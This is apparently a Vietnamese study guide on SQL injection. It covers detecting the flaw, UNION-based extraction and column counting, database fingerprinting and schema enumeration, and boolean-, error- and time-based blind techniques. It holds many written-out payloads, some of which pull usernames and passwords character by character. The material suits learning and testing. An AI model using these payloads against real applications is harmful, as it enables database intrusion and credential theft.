<h1 style="text-align: center; color: green;">SQL Injection</h1>

## 1. SQL Injection là gì
- Cho phép kẻ tấn công can thiệp vào các truy vấn mà ứng dụng thực hiện đối với Database
## 2. Cách phát hiện lỗ hổng tấn công SQL injection
- Kiểm tra ký tự dấu ngoặc đơn ' và tìm kiếm lỗi hoặc các bất thường khác.
- Một số **cú pháp SQL** cụ thể đánh giá giá trị cơ sở của điểm vào và một giá trị khác, đồng thời tìm kiếm sự **khác biệt** có hệ thống trong phản hồi của ứng dụng.
- Các điều kiện Boolean như **OR 1=1 OR 1=2** và tìm kiếm sự khác biệt trong phản hồi của ứng dụng.
- Các Payload được thiết kế để tạo ra độ trễ thời gian khi được thực thi trong một truy vấn SQL, và tìm kiếm sự khác biệt về thời gian phản hồi.

+) Bạn cũng có thể nhanh chóng tìm ra hầu hết các lỗ hổng tấn công SQL injection bằng cách sử dụng Burp Scanner.

<h2 style="text-align: center; color: lightgreen;">Các kĩ thuật Attack</h2>

<h3 style="color: red;">1. Truy xuất data từ bảng DataBase khác (UNION)</h3>

- Sử dụng từ `UNION` để thực hiện một SELECT truy vấn bổ sung và nối kết quả vào truy vấn ban đầu.

Ví dụ: `SELECT name, description FROM products WHERE category = 'Gifts'`

=> Atacker gửi: `' UNION SELECT username, password FROM users--` -> Khiến ứng dụng trả về tất cả username và password cùng với tên và mô tả sản phẩm.

- **UNION cho phép bạn thực hiện một hoặc nhiều SELECT truy vấn bổ sung và thêm kết quả vào truy vấn ban đầu. Ví dụ:**

```sql
SELECT a, b FROM table1 UNION SELECT c, d FROM table2
```
Kết quả hai cột, chứa các giá trị từ các cột a, b trong table1 và các cột c và d trong table2

### 1.1. Xác định số lượng cột cần thiết
- Cách 1: Chèn ORDER BY  

Chèn một loạt **ORDER BY** và tăng chỉ số cột được chỉ định cho đến khi xảy ra lỗi. Dựa vào response lỗi để xác định có bao nhiêu cột

```sql
' ORDER BY 1--
' ORDER BY 2--
' ORDER BY 3--
etc.
```
- Cách 2: UNION SELECT

Gửi một loạt **UNION SELECT** các gói dữ liệu chỉ định số lượng giá trị null khác nhau:
```sql
' UNION SELECT NULL--
' UNION SELECT NULL,NULL--
' UNION SELECT NULL,NULL,NULL--
etc.
```
-> Nếu số lượng giá trị null **không khớp với số lượng cột**, cơ sở dữ liệu sẽ trả về lỗi => Khi số lượng null khớp với số lượng cột, cơ sở dữ liệu sẽ trả về một hàng bổ sung trong tập kết quả, chứa các giá trị null trong mỗi cột.

### 1.2. Tìm các cột có kiểu dữ liệu hữu ích
- Sau khi xác định **số lượng cột** cần thiết hãy kiểm tra từng cột để xem liệu nó có thể chứa dữ liệu chuỗi hay không
```sql
' UNION SELECT 'a',NULL,NULL,NULL--
' UNION SELECT NULL,'a',NULL,NULL--
' UNION SELECT NULL,NULL,'a',NULL--
' UNION SELECT NULL,NULL,NULL,'a'--
```
-> Nếu kiểu dữ liệu của cột đó không tương thích với data chuỗi => Lỗi
-> Nếu không lỗi và phản hồi của ứng dụng chứa một số nội dung bổ sung giá trị chuỗi được chèn, cột đó phù hợp để truy xuất dữ liệu chuỗi.

### 1.3. UNION để lấy dữ liệu thú vị.

- Khi xác định được số lượng cột được trả về bởi truy vấn ban đầu và tìm ra những cột nào có thể chứa dữ liệu chuỗi => Truy xuất ttin quan trọng

**Ví dụ:** Giả sử
```text
- Truy vấn ban đầu trả về hai cột, cả hai đều có thể chứa dữ liệu dạng chuỗi.
- DB chứa một bảng có tên là Users với các cột username, password
``` 
=> Truy xuất nội dung bảng User: 
```sql
' UNION SELECT username, password FROM users--
```
**LƯU Ý:** Nếu k có ttin bảng User và các cột -> **Phải đoán tên các bảng cột** 

=> Cách kiểm tra thông tin các bảng cột DB phần sau

**LƯU Ý:** Do bài này có 2 cột đều string nên mới truy xuất được vậy, but nếu chỉ có **1 cột string** thì sao => **1.4**

### 1.4. Truy xuất nhiều giá trị trong cùng một cột

- Truy xuất nhiều giá trị cùng lúc trong một cột duy nhất bằng cách nối các giá trị lại với nhau.

**Ví Dụ:** Oracle dùng || để nối chuỗi, ~ để phân tách hai chuỗi 
```sql
' UNION SELECT username || '~' || password FROM users--
```
-> VD kết quả: administrator~s3cure

<h4> <span style="color: red;">Lưu ý:</span> Các DB khác nhau sử dụng cú pháp nối chuỗi khác nhau</h4> 

<h3 style="color: red;">2. Thu thập thông tin DB trong SQL injection</h3>

```text
Cần thu thập:
- Loại và phiên bản phần mềm DB.
- Các bảng và cột mà DB chứa.
```
### 2.1. Truy vấn loại và phiên bản cơ sở dữ liệu
Loại DB	Truy vấn
|Loại|Truy Vấn|
|--|--|
|Microsoft, MySQL|SELECT @@version|
|Oracle|SELECT banner FROM v$version|
||SELECT version FROM v$instance|
|PostgreSQL|SELECT version()|

VD: `' UNION SELECT @@version--` -> Xác nhận DB là SQL server

### 2.2. Liệt kê nội dung của DB trừ ORACLE

- Hầu hết các loại cơ sở dữ liệu (ngoại trừ Oracle) đều có `information_schema`: để lấy thông tin về DB

**information_schema.tables:** Liệt kê các bảng DB
**information_schema.columns:** Liệt kê các cột trong từng bảng

<p align="center">
  <img src="./image/kiemtradb.png" width="600">
</p>

### 2.3. Liệt kê nội dung của DB ORACLE
- liệt kê các bảng bằng cách truy vấn **all_tables**:
```sql
SELECT * FROM all_tables
```
- liệt kê các cột bằng cách truy vấn **all_tab_columns**:
```sql
SELECT * FROM all_tab_columns WHERE table_name = 'USERS'
```
<h3 style="color: red;">3. Blind SQL injection</h3>

- Web không hiển thị trực tiếp kết quả truy vấn SQL (khác với UNION-based SQLi).
- Thay vào đó, ta suy luận thông tin thông qua sự khác biệt trong phản hồi của ứng dụng khi điều kiện SQL Đúng/Sai.

Ví dụ: Ứng dụng sử dụng **COOKIE**:
```text
Cookie: TrackingId=xyz
```
- Khi xử lý Cookie, ứng dụng phản hồi Welcome Back! nếu TrackingId hợp lệ.

### 3.1. Khai thác Blind SQL injection bằng cách kích hoạt các response có điều kiện (Boolean-based Blind)

#### B1. Kiểm tra lỗ hổng SQLi
```sql
…xyz' AND '1'='1    -> Welcome back
…xyz' AND '1'='2    -> Không hthị Welcome Back!
```
=> Response thay đổi theo điều kiện SQL, có thể xác định ứng dụng tồn tại **Blind SQL Injection.**

- **Ví Dụ: Giả sử có 1 bảng là Users với có cột Username và Password, và 1 user là Administrator hãy tìm MK người đó**

#### B2. Xác định chữ cái đầu tiên của MK

```sql
1) xyz' AND SUBSTRING((SELECT Password FROM Users WHERE Username = 'Administrator'), 1, 1) > 'm

2) xyz' AND SUBSTRING((SELECT Password FROM Users WHERE Username = 'Administrator'), 1, 1) > 't

3) xyz' AND SUBSTRING((SELECT Password FROM Users WHERE Username = 'Administrator'), 1, 1) = 's
```
1) Hiện: "Welcome back" -> ĐK trên là đúng và ký tự đầu của MK > 'm'
2) Không hiện "Welcome back" -> Sai -> ký tự < 't'
3) Hiện: "Welcome back" -> ký tự đầu MK là: 's'

### 3.2. Khai thác Blind SQL injection bằng cách kích hoạt lỗi có điều kiện (Error-Based SQL)

- Là kỹ thuật SQL Injection mù sử dụng lỗi cơ sở dữ liệu để xác định điều kiện SQL đúng hay sai.

**Áp dụng khi:**
```text
- Website không hiển thị dữ liệu truy vấn. (UNION)

- Boolean-based Blind không hiệu quả vì response HTTP không đổi giữa TRUE và FALSE.

- Quan sát đc sự khác biệt trong response khi DB xảy ra lỗi.
```
**1) Nguyên lý hoạt động**  

Cấu trúc:
```sql
CASE
    WHEN (điều_kiện) THEN biểu_thức_gây_lỗi
    ELSE giá_trị_bình_thường
END
```
- Điều kiện TRUE → thực hiện nhánh THEN → Phát sinh lỗi.
- Điều kiện FALSE → thực hiện nhánh ELSE → không phát sinh lỗi.

Ví dụ:
```sql
1)  xyz' AND (SELECT CASE WHEN (1=2) THEN 1/0 ELSE 'a' END)='a

2)  xyz' AND (SELECT CASE WHEN (1=1) THEN 1/0 ELSE 'a' END)='a
```
1) Case = 'a' -> ĐK Sai -> Không gây lỗi 
2) Case = 1/0 -> ĐK Đúng -> Gây lỗi chia cho 0  

=> Xác định được ĐK đó có đúng không, True nếu gây lỗi

**BT1**: Truy xuất từng ký tự MK
```sql
xyz' AND (SELECT CASE WHEN (SUBSTRING(Password, 1, 1) > 'm') THEN 1/0 ELSE 'a' END FROM Users WHERE username='admin')='a
```
- Đúng -> gây lỗi 1/0 -> Chữ cái đầu tiên của mk > 'm'
- Sai -> Không lỗi -> Chữ đầu < 'm'

### 3.2.1. Trích xuất data nhạy cảm thông qua thông báo lỗi SQL chi tiết

Nguyên nhân: Cấu hình SQL không an toàn khiến ứng dụng hiển thị lỗi SQL chi tiết.

Khai thác:
- Chèn ký tự ' để làm lỗi cú pháp SQL, từ đó xem cấu trúc truy vấn mà ứng dụng thực thi.
- Dựa vào truy vấn lỗi để xác định vị trí chèn payload và viết payload phù hợp.

Ví dụ: Tbao lỗi xuất hiện sau khi chèn ' vào một tham số id:
`nterminated string literal started at position 52 in SQL SELECT * FROM tracking WHERE id = '''. Expected char`

- **CAST()**:  
+) Dùng CAST() để ép kiểu dữ liệu.  
+) Ép chuỗi sang int không hợp lệ khiến SQL báo lỗi và có thể hiển thị dữ liệu cần lấy.

Ví Du: `CAST((SELECT password FROM users WHERE Username = 'admin') AS int)`  
=> **TBao lỗi:**  Secret123: giả sử mk admin
```text
ERROR: invalid input syntax for type integer: "Secret123"
```
### 3.3. Khai thác lỗ hổng SQL injection mù bằng cách kích hoạt độ trễ thời gian

- Các kỹ thuật để kích hoạt độ trễ thời gian phụ thuộc vào loại DB đang được SD.

Ví dụ: SQL Server
```sql
'; IF (1=2) WAITFOR DELAY '0:0:10'--      -> Không gây trễ
'; IF (1=1) WAITFOR DELAY '0:0:10'--      -> Gây trễ
```
=> Truy xuất data bằng cách kiểm tra từng ký tự 1
```sql 
'; IF (SELECT COUNT(Username) FROM Users WHERE Username = 'Administrator' AND SUBSTRING(Password, 1, 1) > 'm') = 1 WAITFOR DELAY '0:0:{delay}'--
```